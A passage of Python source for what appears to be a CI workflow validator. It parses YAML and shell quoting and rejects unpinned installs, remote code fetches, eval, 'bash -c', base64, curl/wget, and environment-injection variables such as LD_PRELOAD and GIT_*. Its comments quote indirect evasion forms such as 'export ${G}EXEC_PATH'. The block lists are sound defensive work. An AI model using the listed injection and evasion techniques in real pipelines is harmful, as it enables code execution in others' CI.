        if len(s) >= 2 and s[0] == "'" and s[-1] == "'":
            return s[1:-1].replace("''", "'")
        return val

    def _blank_flow_step_names(line: str) -> str:
        """Blank `name: <val>` entries inside `{...}` flow mappings so step/job
        display names such as `- {name: use-node, run: echo hi}` are not scanned as
        shell commands while keeping `run:`/`uses:`/`with:`/`container:` intact."""
        if "{" not in line:
            return line
        return re.sub(
            r"""([\{,]\s*)(['"]?name['"]?\s*:)\s*(?:"(?:[^"\\]|\\.)*"|'(?:[^']|'')*'|[^,\}]+)""",
            r"\1\2 ",
            line,
        )

    def _prepare_yaml_for_shell_norm(raw_text: str, *, strip_names: bool = False) -> str:
        no_comments = _strip_yaml_comments(raw_text)
        src_lines = no_comments.splitlines()
        out_lines: list[str] = []
        in_block = False
        block_parent_indent = 0
        block_content_indent: int | None = None
        key_val_re = re.compile(
            r"""^(\s*(?:-\s+)?(?:(?:"(?:[^"\\]|\\.)*"|'(?:[^']|'')*'|[A-Za-z0-9_.-]+)\s*:\s*))(.+)$"""
        )
        name_key_re = re.compile(r"""^(\s*(?:-\s+)?)['"]?name['"]?\s*:\s*.*$""")

        for line in src_lines:
            stripped = line.strip()
            indent = len(line) - len(line.lstrip())
            if in_block:
                if not stripped:
                    out_lines.append(line)
                    continue
                if block_content_indent is None:
                    if indent > block_parent_indent:
                        block_content_indent = indent
                        out_lines.append(line)
                        continue
                    in_block = False
                elif indent >= block_content_indent:
                    out_lines.append(line)
                    continue
                else:
                    in_block = False
                    block_content_indent = None

            if re.search(r":\s*[|>][+-]?\d*\s*$", line):
                in_block = True
                dm = re.match(r"^(\s*)-\s+", line)
                block_parent_indent = len(dm.group(1)) if dm else indent
                block_content_indent = None
                out_lines.append(_decode_yaml_escapes(line))
                continue

            if strip_names and name_key_re.match(line):
                dm = re.match(r"^(\s*-\s+)", line)
                out_lines.append((dm.group(1) + "name:") if dm else "")
                continue

            proc_line = _blank_flow_step_names(line) if strip_names else line
            if "{" in proc_line:
                # Decode YAML-quoted scalar values inside flow mappings (`- {run: "..."}`).
                def _flow_val_repl(fm: re.Match[str]) -> str:
                    return fm.group(1) + _unwrap_yaml_quoted_scalar(fm.group(2))

                proc_line = re.sub(
                    r"""([\{,]\s*(?:"[^"]*"|'[^']*'|[A-Za-z0-9_.-]+)\s*:\s*)("(?:[^"\\]|\\.)*"|'(?:[^']|'')*')""",
                    _flow_val_repl,
                    proc_line,
                )
                out_lines.append(_decode_yaml_escapes(proc_line))
                continue

            kvm = key_val_re.match(proc_line)
            if kvm:
                prefix = _decode_yaml_escapes(kvm.group(1))
                val = _unwrap_yaml_quoted_scalar(kvm.group(2))
                out_lines.append(prefix + val)
            else:
                out_lines.append(_decode_yaml_escapes(proc_line))
        return "\n".join(out_lines)

    def _normalize_shell_quotes_and_escapes(text: str) -> str:
        """Normalize shell quotes, line continuations, and single-pass backslash escapes.

        - Inside shell single quotes (`'...'`), all characters (including backticks
          and backslashes) are literal in POSIX sh, so single-quoted backticks
          (`echo '\\`hi\\`'`) are masked as literal text and backslashes are not folded.
        - Outside single quotes, backslash escapes are unescaped in ONE pass (POSIX sh
          semantics): `pn\\pm` -> `pnpm` (caught), while double backslash `pn\\\\pm`
          unescapes once to literal `pn\\pm` (not over-folded into `pnpm`, INV-08/INV-09).
        - Shell metacharacters inside quotes (`;|&()<>[]` and newlines) are
          literal argument text, not syntax, so they are masked: quoted
          `echo "a; b"` is one segment, and a quoted `"<<EOF"`/`"[["` can
          neither start a heredoc/`[[ ... ]]` erasure that hides the next
          command line nor be split into a phantom command (INV-08/INV-09).
          `$`/`{}` stay visible so pinned `${VAR}` forms still check.
        """
        quoted_meta = set(";|&()<>[]")
        out: list[str] = []
        q = ""
        subst_depth = 0
        i = 0
        n = len(text)
        while i < n:
            ch = text[i]
            if q == "'":
                if ch == "'":
                    q = ""
                elif ch == "`":
                    out.append("\x00SQBT\x00")
                elif ch in quoted_meta:
                    out.append("\x00")
                elif ch == "\n":
                    out.append(" ")
                else:
                    out.append(ch)
                i += 1
                continue
            if q == '"':
                if ch == '"':
                    q = ""
                    i += 1
                    continue
                if ch == "\\" and i + 1 < n:
                    nxt = text[i + 1]
                    if nxt == "\n":
                        i += 2
                        while i < n and text[i] in " \t":
                            i += 1
                        out.append(" ")
                        continue
                    if nxt == "`":
                        out.append("\x00SQBT\x00")
                        i += 2
                        continue
                    if nxt == '"':
                        i += 2
                        continue
                    if nxt in ("\\", "$"):
                        out.append(nxt)
                        i += 2
                        continue
                    out.append("\\")
                    out.append("\x00" if nxt in quoted_meta else nxt)
                    i += 2
                    continue
                if ch == "(" and (subst_depth > 0 or (out and out[-1] == "$")):
                    # `$(...)` inside double quotes still executes; keep its
                    # parentheses (and the pinned-form check) visible.
                    subst_depth += 1
                    out.append(ch)
                elif ch == ")" and subst_depth > 0:
                    subst_depth -= 1
                    out.append(ch)
                elif ch in quoted_meta and subst_depth == 0:
                    out.append("\x00")
                elif ch == "\n" and subst_depth == 0:
                    out.append(" ")
                else:
                    out.append(ch)
                i += 1
                continue
            # Unquoted shell context
            if ch in ("'", '"'):
                q = ch
                i += 1
                continue
            if ch == "\\" and i + 1 < n:
                nxt = text[i + 1]
                if nxt == "\n":
                    i += 2
                    while i < n and text[i] in " \t":
                        i += 1
                    out.append(" ")
                    continue
                if nxt == "`":
                    out.append("\x00SQBT\x00")
                    i += 2
                    continue
                out.append(nxt)
                i += 2
                continue
            out.append(ch)
            i += 1
        return "".join(out)

    def normalize_cmd_text(raw_text: str, *, strip_names: bool = False) -> str:
        prepared = _prepare_yaml_for_shell_norm(raw_text, strip_names=strip_names)
        return _normalize_shell_quotes_and_escapes(prepared)

    # apt/apt-get options that take a separate argument; parsed so that options placed
    # before the subcommand (`apt-get -y install pandoc`) and bundled short options
    # (`apt-get -yt noble install pandoc`) are recognised and option values
    # (`apt-get install -t noble pandoc=1.0`) are not mistaken for package names
    # (INV-08/INV-09).
    apt_short_opts_with_arg = set("octa")
    apt_long_opts_with_arg = {
        "--option", "--config-file", "--target-release", "--host-architecture",
        "--default-release",
    }

    def apt_option_needs_arg(token: str) -> bool:
        if token.startswith("--"):
            return "=" not in token and token in apt_long_opts_with_arg
        if token.startswith("-") and len(token) > 1:
            body = token[1:]
            for idx, ch in enumerate(body):
                if ch in apt_short_opts_with_arg:
                    # arg attached in the same token (`-tnoble`) unless this is the last char
                    return idx == len(body) - 1
        return False

    def apt_install_arg_spans(text: str) -> list[tuple[int, int]]:
        """Return (start, end) offsets of the arguments after `install`/`reinstall`
        for each apt/apt-get/aptitude/nala invocation, regardless of option placement."""
        spans: list[tuple[int, int]] = []
        for am in re.finditer(
            r"(?<![A-Za-z0-9_.-])(?:apt(?:-get)?|aptitude|nala)\b([^\n;&|]*)", text
        ):
            args_start = am.start(1)
            args = am.group(1)
            pos = 0
            sub = None
            sub_end = 0
            while True:
                tm = re.compile(r"\S+").search(args, pos)
                if not tm:
                    break
                tok = tm.group(0)
                if tok == "--":
                    pos = tm.end()
                    continue
                if tok.startswith("-"):
                    if apt_option_needs_arg(tok):
                        nm = re.compile(r"\S+").search(args, tm.end())
                        pos = nm.end() if nm else len(args)
                    else:
                        pos = tm.end()
                    continue
                sub = tok
                sub_end = tm.end()
                break
            if sub in ("install", "reinstall"):
                end_trim = len(args.rstrip())
                spans.append((args_start + sub_end, args_start + end_trim))
        return spans

    def check_commands(text: str, rel: str) -> None:
        # Any `GIT_*` environment variable in workflow/job/step `env:` or a
        # `run:` shell assignment can redirect git's exec path, config, ssh
        # command, external diff, etc. The legitimate workflows use none.
        for gm in re.finditer(r"(?<![A-Za-z0-9_])GIT_[A-Z0-9_]+", text):
            errors.append(
                f"{rel}: dangerous git environment variable `{gm.group(0)}` is forbidden "
                "(git config/exec-path injection, INV-08)"
            )
        # Other environment variables that redirect tool/library resolution or
        # code loading when injected into `env:` or the shell (INV-08).
        for env_name in (
            "PATH", "LD_PRELOAD", "LD_LIBRARY_PATH", "LD_AUDIT", "NODE_OPTIONS", "NODE_PATH",
            "HOME", "RUSTC_WRAPPER", "RUSTC", "RUSTDOC", "CARGO_BUILD_RUSTC_WRAPPER",
            "PYTHONPATH", "PYTHONHOME", "BASH_ENV", "SHELL", "IFS", "CDPATH", "GLOBIGNORE",
            "PROMPT_COMMAND", "ENV",
        ):
            if re.search(rf"(?<![A-Za-z0-9_]){env_name}\s*(?:=|:)", text):
                errors.append(
                    f"{rel}: dangerous environment variable `{env_name}` assignment/definition is forbidden (INV-08)"
                )
        for gh_env in ("GITHUB_ENV", "GITHUB_OUTPUT", "GITHUB_PATH"):
            if re.search(rf"(?<![A-Za-z0-9_]){gh_env}(?![A-Za-z0-9_])", text):
                errors.append(
                    f"{rel}: `{gh_env}` environment-file access is forbidden in workflows (env injection, INV-08)"
                )
        if re.search(r"(?<![A-Za-z0-9_])export\s+", text):
            errors.append(f"{rel}: `export` is forbidden in workflows (environment injection, INV-08)")
        # Only the pinned top-level `env:` block in guide-pdf.yml may define
        # environment variables; job/step `env:` and other keys are rejected.
        nlines = text.splitlines()
        for i, line in enumerate(nlines):
            em = re.match(r"^(\s*)(?:-\s*)?env\s*:\s*(.*)$", line)
            if not em:
                continue
            indent = len(em.group(1))
            rest = em.group(2).strip()
            if indent != 0 or rel != ".github/workflows/guide-pdf.yml":
                errors.append(
                    f"{rel}: `env:` is only allowed as the pinned top-level KLAW_*_REV block in "
                    f"guide-pdf.yml (found at line {i + 1}, INV-08)"
                )
                continue
            if rest:
                errors.append(
                    f"{rel}: top-level `env:` must use a block mapping of the four pinned KLAW_*_REV entries"
                )
            j = i + 1
            while j < len(nlines):
                nxt = nlines[j]
                if nxt.strip() and (len(nxt) - len(nxt.lstrip())) == 0:
                    break
                km = re.match(r"^\s+([A-Za-z_][A-Za-z0-9_]*)\s*:\s*\S?", nxt)
                if km and km.group(1) not in rev_vars:
                    errors.append(
                        f"{rel}: top-level env key `{km.group(1)}` is not one of the pinned "
                        "KLAW_*_REV variables (INV-08)"
                    )
                j += 1
        # Shell command substitution and variable references are pinned to the
        # reviewed forms; indirect names/env composition (`G=GIT_; export
        # ${G}EXEC_PATH`, `C=-c; git $C`, `P=pnpm; ${P:-pn}pm dlx`) are rejected.
        yaml_expr_free = re.sub(r"\$\{\{[^}]*\}\}", "", text)
        # Backtick command substitution is equivalent to `$(...)` and is never used by the
        # pinned workflows; reject it outright (INV-08).
        if "`" in text:
            errors.append(f"{rel}: backtick command substitution is forbidden in workflows (INV-08)")
        # `--write` rewrites index/README inside CI, auto-fixing drift so the gate would
        # pass on a modified runner instead of the committed tree (INV-03/INV-10).
        # Only reject `--write` when passed to guide-checking tools (`check_guide`,
        # `guide-check`, `klaw-tools`), not harmless `echo --write` or unrelated tools.
        for wseg in re.split(r"[\n;|&()]", text):
            cseg = re.sub(r"^(?:-\s+|>\s+|run\s*:\s*)+", "", wseg.strip()).strip()
            if (
                re.search(r"(?<![A-Za-z0-9_-])--write(?![A-Za-z0-9_-])", cseg)
                and not re.match(r"^(?:echo|printf)\b", cseg)
                and re.search(r"(?:check_guide|guide[-_]check|klaw-tools)\b", cseg)
            ):
                errors.append(
                    f"{rel}: CI must not pass `--write` (auto-fix in CI is forbidden; INV-03/INV-10)"
                )
                break
        allowed_cmd_subst = "$(git -C ${dest} rev-parse HEAD)"
        for cm in re.finditer(r"\$\([^)]*\)", yaml_expr_free):
            if cm.group(0) != allowed_cmd_subst:
                errors.append(
                    f"{rel}: command substitution `{cm.group(0)}` is not allowed in workflows "
                    f"(only `{allowed_cmd_subst}`; INV-08)"
                )
        if "$(" in yaml_expr_free.replace(allowed_cmd_subst, ""):
            errors.append(f"{rel}: unpinned command substitution is forbidden in workflows (INV-08)")
        allowed_shell_vars = {"repo", "rev", "dest", "actual", "f", "PWD", "GITHUB_SHA", *rev_vars}
        for vm in re.finditer(r"\$\{([^}]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)", yaml_expr_free):
            if vm.group(2) is not None:
                name = vm.group(2)
                if name not in allowed_shell_vars:
                    errors.append(
                        f"{rel}: shell variable expansion `${name}` is not in the pinned allowlist (INV-08)"
                    )
                continue
            inner = vm.group(1)
            om = re.fullmatch(r"([A-Za-z_][A-Za-z0-9_]*)(.*)", inner, flags=re.DOTALL)
            if not om:
                errors.append(
                    f"{rel}: shell expansion `${{{inner}}}` is not in the pinned allowlist (INV-08)"
                )
                continue
            name, op = om.group(1), om.group(2)
            if op == "":
                if name not in allowed_shell_vars:
                    errors.append(
                        f"{rel}: shell variable expansion `${{{name}}}` is not in the pinned allowlist (INV-08)"
                    )
            elif name == "spec" and op in ("%%:*", "#*:"):
                pass
            else:
                errors.append(
                    f"{rel}: shell expansion `${{{inner}}}` is not in the pinned allowlist (INV-08)"
                )
        # Shell variable assignments must be the exact pinned lines in
        # guide-pdf.yml; indirect carriers (`G=GIT_`, `C=-c`, `P=pnpm`,
        # `rev=-c` in another workflow) are rejected (INV-08).
        pinned_assign_lines = {
            "rev=${spec#*:}",
            "repo=${spec%%:*}",
            "dest=/tmp/klaw-siblings/${repo}",
            "actual=$(git -C ${dest} rev-parse HEAD)",
            "run: RUSTFLAGS= cargo install --git https://github.com/klaw-lean4/klaw-lean4 "
            "--rev ${KLAW_LEAN4_REV} klaw-tools --locked",
        }
        # `pkg=version` arguments of an apt install are version pins, not
        # shell assignments; only those exact tokens are exempt below.
        apt_spans = apt_install_arg_spans(text)
        for am in re.finditer(r"(^|[\s;|&(])([A-Za-z_][A-Za-z0-9_]*)\s*=(?!=)", text, flags=re.MULTILINE):
            if any(start <= am.start(2) < end for start, end in apt_spans):
                continue
            assigned = am.group(2)
            line_start = text.rfind("\n", 0, am.start(2)) + 1
            line_end = text.find("\n", am.end(2))
            line = text[line_start: line_end if line_end != -1 else len(text)].strip()
            if rel == ".github/workflows/guide-pdf.yml" and line in pinned_assign_lines:
                continue
            errors.append(
                f"{rel}: shell variable assignment `{assigned}=` is not in the pinned allowlist (INV-08)"
            )
        # `for` loop variables may only be the pinned `spec` (sibling loop) and
        # `f` (pages verify loop); other loop bindings could reassign pinned locals.
        for flm in re.finditer(r"(?<![A-Za-z0-9_])for\s+([A-Za-z_][A-Za-z0-9_]*)\s+in\b", text):
            if flm.group(1) not in ("spec", "f"):
                errors.append(
                    f"{rel}: `for {flm.group(1)} in` loop variable is not in the pinned allowlist (INV-08)"
                )
        for shell_builtin in ("read", "mapfile", "readarray", "declare", "typeset", "unset", "let", "alias"):
            if re.search(
                rf"(?:^|[\n;|&(]\s*|run:\s*)(?:sudo\s+)?{shell_builtin}\s", text, flags=re.MULTILINE
            ):
                errors.append(
                    f"{rel}: shell builtin `{shell_builtin}` is forbidden in workflows (variable/env mutation, INV-08)"
                )
        # A shell variable may never stand in for the command name.
        for vc in re.finditer(r"(?:^|[;|&(]\s*|run:\s*)(?:sudo\s+)?\$(?:\{)?([A-Za-z_][A-Za-z0-9_]*)", yaml_expr_free, flags=re.MULTILINE):
            if vc.group(1) not in ("PWD", "GITHUB_SHA"):
                errors.append(
                    f"{rel}: shell variable `${{{vc.group(1)}}}` cannot be used as a command name (INV-08)"
                )

        # Obfuscated/indirect command execution defeats any pinning gate.
        shell_names_pat = (
            r"(?:bash|sh|zsh|dash|ksh|ksh93|mksh|pdksh|oksh|lksh|ash|yash|hush|"
            r"csh|tcsh|fish|elvish|osh|oil)"
        )
        wrapper_prefix_pat = (
            r"(?:(?:sudo|doas|su|sg|env|command|builtin|exec|nohup|setsid|time|"
            r"stdbuf|nice|ionice|chrt|taskset|flock|watch|parallel|chroot|unshare|"
            r"nsenter|strace|ltrace)(?:\s+-[A-Za-z0-9]+)*(?:\s+-n\s*\d+)?"
            r"|timeout(?:\s+-[A-Za-z0-9]+)*(?:\s+\S+)?"
            r"|xargs(?:\s+-[A-Za-z0-9]+)*)\s+"
        )
        for pat, label in (
            (r"(?<![A-Za-z0-9_])eval(?![A-Za-z0-9_])", "eval"),
            (
                rf"(?<![A-Za-z0-9_.-])(?:/[A-Za-z0-9_./+-]*/)?(?:[A-Za-z0-9_.]*-)*{shell_names_pat}(?:\.exe)?\b[^\n;|&]*\s-(?:[A-Za-z]*c[A-Za-z]*|-command)\b",
                "shell -c",
            ),
            (
                r"(?:^|[|;&(){},]\s*|-\s+run:\s*|run:\s*|-\s*(?:exec|execdir|ok|okdir)\s+)"
                rf"(?:{wrapper_prefix_pat})*"
                rf"(?:/[A-Za-z0-9_./+-]*/)?(?:[A-Za-z0-9_.]*-)*{shell_names_pat}(?:\.exe)?"
                r"(?=$|[\s;|&(){}<>])",
                "subshell invocation",
            ),
            (
                r"(?:^|[|;&(){},]\s*|-\s+run:\s*|run:\s*)"
                rf"(?:{wrapper_prefix_pat})*"
                r"(?:busybox\s+(?:sh|ash|hush)|(?:/[A-Za-z0-9_./+-]*/)?script(?:\.exe)?)"
                r"(?=$|[\s;|&(){}<>])",
                "subshell invocation",
            ),
            (
                r"(?:^|[\n|;&(){},]\s*|-\s+run:\s*|run:\s*)"
                rf"(?:{wrapper_prefix_pat})*"
                r"(?:source|\.)(?=\s+\S)",
                "subshell invocation",
            ),
            (r"(?<![A-Za-z0-9_.-])(?:pwsh|powershell)(?:\.exe)?(?![A-Za-z0-9_.-])", "shell -c"),
            (r"(?<![A-Za-z0-9_])base64(?![A-Za-z0-9_])", "base64"),
            (r"(?<![A-Za-z0-9_])(?:curl|wget)(?![A-Za-z0-9_])", "curl/wget download"),
            (r"\bgh\s+repo\s+clone\b", "gh repo clone"),
            (r"(?:^|[;|&]\s*|run:\s*)(?:sudo\s+)?\$\{?[A-Za-z_][A-Za-z0-9_]*\}?\s+(?:install|clone|fetch)\b", "variable-command install/clone/fetch"),
            (r"(?<![A-Za-z0-9_.-])(?:pip[0-9.]*|pipx)(?:\.exe)?\s+install\b", "pip install"),
            (r"(?<![A-Za-z0-9_])pipx\s+run\b", "pipx run (unpinned tool run)"),
            (r"(?<![A-Za-z0-9_.-])(?:poetry|pdm|pipenv)\s+(?:add|install|run)\b", "unpinned Python package manager"),
            (r"(?<![A-Za-z0-9_.-])(?:conda|mamba|micromamba|pixi)\s+(?:install|create|run|update|add|global)\b", "conda/mamba install"),
            (r"(?<![A-Za-z0-9_.-])snap\s+(?:install|refresh)\b", "snap install"),
            (r"(?<![A-Za-z0-9_.-])flatpak\s+(?:install|update|run)\b", "flatpak install"),
            (r"(?<![A-Za-z0-9_.-])brew\s+(?:install|upgrade|bundle|tap)\b", "brew install"),
            (r"(?<![A-Za-z0-9_.-])port\s+install\b", "MacPorts port install"),
            (r"(?<![A-Za-z0-9_.-])dpkg(?:-deb)?\b[^\n;|&]*\s(?:-[A-Za-z]*[iR][A-Za-z]*|--install|--unpack)\b", "dpkg -i local package install"),
            (r"(?<![A-Za-z0-9_.-])gdebi\b", "gdebi package install"),
            (r"(?<![A-Za-z0-9_.-])apk\b[^\n;|&]*\b(?:add|upgrade)\b", "apk add/upgrade"),
            (r"(?<![A-Za-z0-9_.-])(?:dnf5?|yum|microdnf|tdnf)\b[^\n;|&]*\b(?:install|reinstall|update|upgrade|localinstall)\b", "dnf/yum install"),
            (r"(?<![A-Za-z0-9_.-])zypper\b[^\n;|&]*\b(?:install|in|update|up)\b", "zypper install"),
            (r"(?<![A-Za-z0-9_.-])pacman\b[^\n;|&]*\s-(?:[A-Za-z]*[SU][A-Za-z]*|-sync|-upgrade)\b", "pacman install"),
            (r"(?<![A-Za-z0-9_.-])rpm\b[^\n;|&]*\s-(?:[A-Za-z]*[iU][A-Za-z]*|-install|-upgrade)\b", "rpm install"),
            (r"(?<![A-Za-z0-9_.-])(?:emerge|xbps-install|pkg_add)\b", "system package install"),
            (r"(?<![A-Za-z0-9_.-])(?:opkg|pkg)\s+(?:install|add)\b", "pkg/opkg install"),
            (r"(?<![A-Za-z0-9_.-])(?:nix-env|nix-shell)\b", "nix unpinned environment"),
            (r"(?<![A-Za-z0-9_.-])nix\s+(?:profile\s+install|run|shell)\b", "nix unpinned package"),
            (r"(?<![A-Za-z0-9_.-])guix\s+(?:install|package|shell)\b", "guix unpinned package"),
            (r"(?<![A-Za-z0-9_.-])(?:choco|chocolatey|winget|scoop)\s+install\b", "Windows package install"),
            (r"(?<![A-Za-z0-9_.-])(?:apt(?:-get)?|aptitude|nala)\b[^\n;|&]*\b(?:upgrade|dist-upgrade|full-upgrade|safe-upgrade)\b", "unpinned apt upgrade"),
            (r"\bnpm\s+(?:install|i|add)\b", "npm install (use npm ci)"),
            (r"(?<![A-Za-z0-9_])npm\s+exec\b", "npm exec (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_])npm\s+x\b", "npm x (unpinned remote package)"),
            (r"\b(?:yarn|pnpm)\s+add\b", "yarn/pnpm add"),
            (
                r"(?<![A-Za-z0-9_.-])(?:yarn|pnpm)\b[^\n;|&]*\bglobal\s+(?:add|upgrade|update|up|install|i)\b",
                "yarn/pnpm global install",
            ),
            (
                r"(?<![A-Za-z0-9_.-])(?:yarn|pnpm)\s+(?:add|install|i|update|up|upgrade)\b[^\n;|&]*\s(?:-[A-Za-z]*g[A-Za-z]*|--global)(?![A-Za-z0-9_-])",
                "yarn/pnpm global install",
            ),
            (
                r"(?<![A-Za-z0-9_.-])(?:yarn|pnpm)\s+(?:-g|--global)\s+(?:add|install|i|update|up|upgrade)\b",
                "yarn/pnpm global install",
            ),
            (
                r"(?<![A-Za-z0-9_.-])bun\s+(?:add|install|i)\b[^\n;|&]*\s(?:-g|--global)(?![A-Za-z0-9_-])",
                "bun global install",
            ),
            (r"(?<![A-Za-z0-9_.-])deno\s+install\b", "deno install (unpinned executable install)"),
            (r"(?<![A-Za-z0-9_\\])pnpm\b[^\n;|&]*\bdlx\b", "pnpm dlx (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_\\])yarn\b[^\n;|&]*\bdlx\b", "yarn dlx (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_\\])corepack\b[^\n;|&]*\bdlx\b", "corepack dlx (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_])bunx(?![A-Za-z0-9_])", "bunx (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_])uv\s+run\b[^\n;|&]*--with\b", "uv run --with (unpinned dependency fetch)"),
            (r"(?<![A-Za-z0-9_])deno\s+run\b[^\n;|&]*https?://", "deno run remote URL (unpinned remote code)"),
            (r"(?<![A-Za-z0-9_])deno\s+(?:run|install|add)\b[^\n;|&]*(?:npm:|jsr:)", "deno npm:/jsr: remote package (unpinned remote code)"),
            (r"\bgem\s+install\b", "gem install"),
            (r"\bdotnet\s+tool\s+install\b", "dotnet tool install"),
            (r"(?<![A-Za-z0-9_.-])(?:composer\s+(?:require|global|create-project)|luarocks\s+install|cpanm?\b|helm\s+(?:install|upgrade)|(?:cabal|stack|opam)\s+install)\b", "ecosystem package install"),
            (r"\bgo\s+install\b", "go install"),
            (r"@latest\b", "moving `@latest` package tag"),
            (r"(?<![A-Za-z0-9_])npx\s+(?:--yes|-y)\b", "npx --yes (unpinned remote package)"),
            (r"(?<![A-Za-z0-9_])uvx(?![A-Za-z0-9_])", "uvx (unpinned tool run)"),
            (r"(?<![A-Za-z0-9_])uv\s+tool\s+(?:run|install)\b", "uv tool run/install"),
            (r"(?<![A-Za-z0-9_])rustup\s+toolchain\s+(?:install|add)\b", "rustup toolchain install/add (unpinned toolchain)"),
            (r"(?<![A-Za-z0-9_])rustup\s+override\b", "rustup override (unpinned toolchain override)"),
            (r"(?<![A-Za-z0-9_])rustup\s+run\b", "rustup run (unpinned toolchain execution)"),
            (
                r"(?<![A-Za-z0-9_.-])(?:volta|nvm|fnm|mise|asdf|proto)\s+(?:install|use|add|pin)\b",
                "runtime version manager install/use (unpinned runtime fetch)",
            ),
            (r"(?<![A-Za-z0-9_.-])yarn\s+plugin\s+import\b", "yarn plugin import (unpinned plugin fetch)"),
            (r"(?<![A-Za-z0-9_.-])(?:pnpm|yarn|npm)\s+self-update\b", "pnpm/yarn/npm self-update (moving self upgrade)"),
            (r"(?<![A-Za-z0-9_])cargo\s+binstall\b", "cargo binstall (unpinned binary install)"),
            (r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*sort\b[^\n;|&]*--compress-program", "sort --compress-program (arbitrary program execution)"),
        ):
            if re.search(pat, text, flags=re.MULTILINE):
                errors.append(f"{rel}: {label} is forbidden in workflows (unpinned code fetch, INV-08)")

        # Container CLI (`docker` / `podman` / `nerdctl`) invocations in `run:` steps must
        # pin any `run`/`pull`/`create` image by `@sha256:<64-hex>` digest and may not run
        # ad-hoc `build`/`compose` inside workflows (INV-08).
        docker_opts_with_arg = {
            "-v", "--volume", "-e", "--env", "--env-file", "-w", "--workdir",
            "-u", "--user", "-p", "--publish", "-l", "--label", "--name",
            "--network", "--net", "--entrypoint", "--platform", "--cpus",
            "--memory", "-m", "--mount", "--pull", "--restart", "--hostname",
            "-h", "--add-host", "--cap-add", "--cap-drop", "--security-opt",
            "--shm-size", "--tmpfs", "--ulimit", "--pid", "--ipc", "--uts",
            "--cgroupns", "--gpus", "--device", "--cidfile", "--log-driver",
            "--log-opt",
        }
        docker_short_with_arg = set("vewulpmh")
        for dm in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*(docker|podman|nerdctl)(?:\.exe)?(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            cli_name, drest = dm.group(1), dm.group(2)
            dtoks = drest.split()
            di = 0
            while di < len(dtoks) and dtoks[di].startswith("-"):
                dt = dtoks[di]
                if dt in ("-H", "--host", "-c", "--context", "-l", "--log-level", "--config"):
                    di += 2
                else:
                    di += 1
            if di >= len(dtoks):
                continue
            dsub = dtoks[di]
            di += 1
            if dsub in ("container", "image", "builder") and di < len(dtoks):
                dsub = dtoks[di]
                di += 1
            if dsub in ("build", "buildx", "compose"):
                errors.append(
                    f"{rel}: `{cli_name} {dsub}` is forbidden in workflows (unpinned container build, INV-08)"
                )
                continue
            if dsub in ("run", "pull", "create"):
                img_toks: list[str] = []
                while di < len(dtoks):
                    dt = dtoks[di]
                    if dt == "--":
                        img_toks.extend(dtoks[di + 1:])
                        break
                    if dt.startswith("--"):
                        if "=" in dt:
                            di += 1
                        elif dt in docker_opts_with_arg:
                            di += 2
                        else:
                            di += 1
                        continue
                    if dt.startswith("-") and len(dt) > 1:
                        short_body = dt[1:]
                        needs_next = any(
                            ch in docker_short_with_arg and pos == len(short_body) - 1
                            for pos, ch in enumerate(short_body)
                        )
                        di += 2 if needs_next else 1
                        continue
                    img_toks.append(dt)
                    di += 1
                    if dsub != "pull":
                        # run/create: first positional is the image, the
                        # rest is the container command.
                        break
                # pull: EVERY positional is an image and must be pinned.
                checked_imgs = img_toks if dsub == "pull" else img_toks[:1]
                if not checked_imgs:
                    errors.append(
                        f"{rel}: `{cli_name} {dsub}` image `<missing>` must be pinned "
                        "by @sha256:<64-hex> digest (moving tag is forbidden; INV-08)"
                    )
                for img_tok in checked_imgs:
                    if not re.fullmatch(r"[^\s@]+@sha256:[0-9a-f]{64}", img_tok):
                        errors.append(
                            f"{rel}: `{cli_name} {dsub}` image `{img_tok}` must be pinned "
                            "by @sha256:<64-hex> digest (moving tag is forbidden; INV-08)"
                        )

        # Interpreter invocations are pinned to the only reviewed forms
        # (`python3 scripts/check_guide.py [--test-pdf] [--check-pdf]`); inline
        # execution (`python3 -c`, `node -e`, `R -e`, `julia -e`, `groovy -e`,
        # `tclsh`, `jshell`, `java Evil.java`, `cmake -P`, `go run`, `pythonw`,
        # `node.exe`), stdin scripts (`python3 -`), or any other script/module is
        # arbitrary code execution just like `eval`/`bash -c` (INV-08).
        allowed_interp_cmds = {
            "python3 scripts/check_guide.py",
            "python3 scripts/check_guide.py --test-pdf",
            "python3 scripts/check_guide.py --check-pdf",
            "python3 scripts/check_guide.py --test-pdf --check-pdf",
            "python3 scripts/check_guide.py --check-pdf --test-pdf",
        }
        allowed_hyphen_interp_tokens = {
            "setup-node",
            "setup-python",
            "actions/setup-node",
            "actions/setup-python",
        }
        interp_names_multi = (
            r"pythonw|python|pypyw|pypy|jython|ironpython|micropython|circuitpython|"
            r"luajit|lua|fennel|nodejs|node|ts-node|tsx|gjs|qjs|rhino|jjs|hermes|"
            r"perl|raku|rakudo|ruby|irb|erb|php|hhvm|deno|bun|powershell|pwsh|"
            r"cscript|wscript|osascript|gawk|mawk|nawk|awk|Rscript|tclsh|jimsh|"
            r"wish|expect|julia|groovysh|groovy|jbang|kotlin|kotlinc|scala-cli|"
            r"scala|jshell|clojure|clj|babashka|bb|guile|racket|mzscheme|gosh|"
            r"scheme|chezscheme|chez|petite|bigloo|janet|hy|csi|gsi|sbcl|clisp|elixir|iex|escript|"
            r"erl|xonsh|nushell|nu|octave|matlab|swipl|ghci|ghc|runghc|runhaskell|scalac|"
            r"ocamlrun|ocaml|utop|idris|coqtop|maxima|wolframscript|rust-script|coursier|amm|"
            r"sml|poly|mosml|fsharpi|fsharp|agda|dart|emacs|quickjs|duk|mujs|d8|jsc|"
            r"ecl|ccl|abcl|newlisp|picolisp|gxi|gforth|gst|pike|haxe|rdmd|jruby|"
            r"truffleruby|mruby|wasmtime|wasmer|wasm3|iwasm|mono|wine|kawa|sisc|"
            r"stklos|sagittarius|sash|larceny|ikarus|vicare|ypsilon|mosh|gauche|chicken"
        )
        interp_token_re = re.compile(
            r"(?<![A-Za-z0-9_./\\-])"
            r"(?:[A-Za-z]:[\\/][A-Za-z0-9_./\\+-]*|/?(?:[A-Za-z0-9_.+-]+/)+)?"
            r"(?:"
            rf"(?:[A-Za-z0-9_.]+-)*(?:{interp_names_multi})[0-9.]*"
            # `R` plus versioned forms (`R4.3`, `R-4.3.0`); the trailing
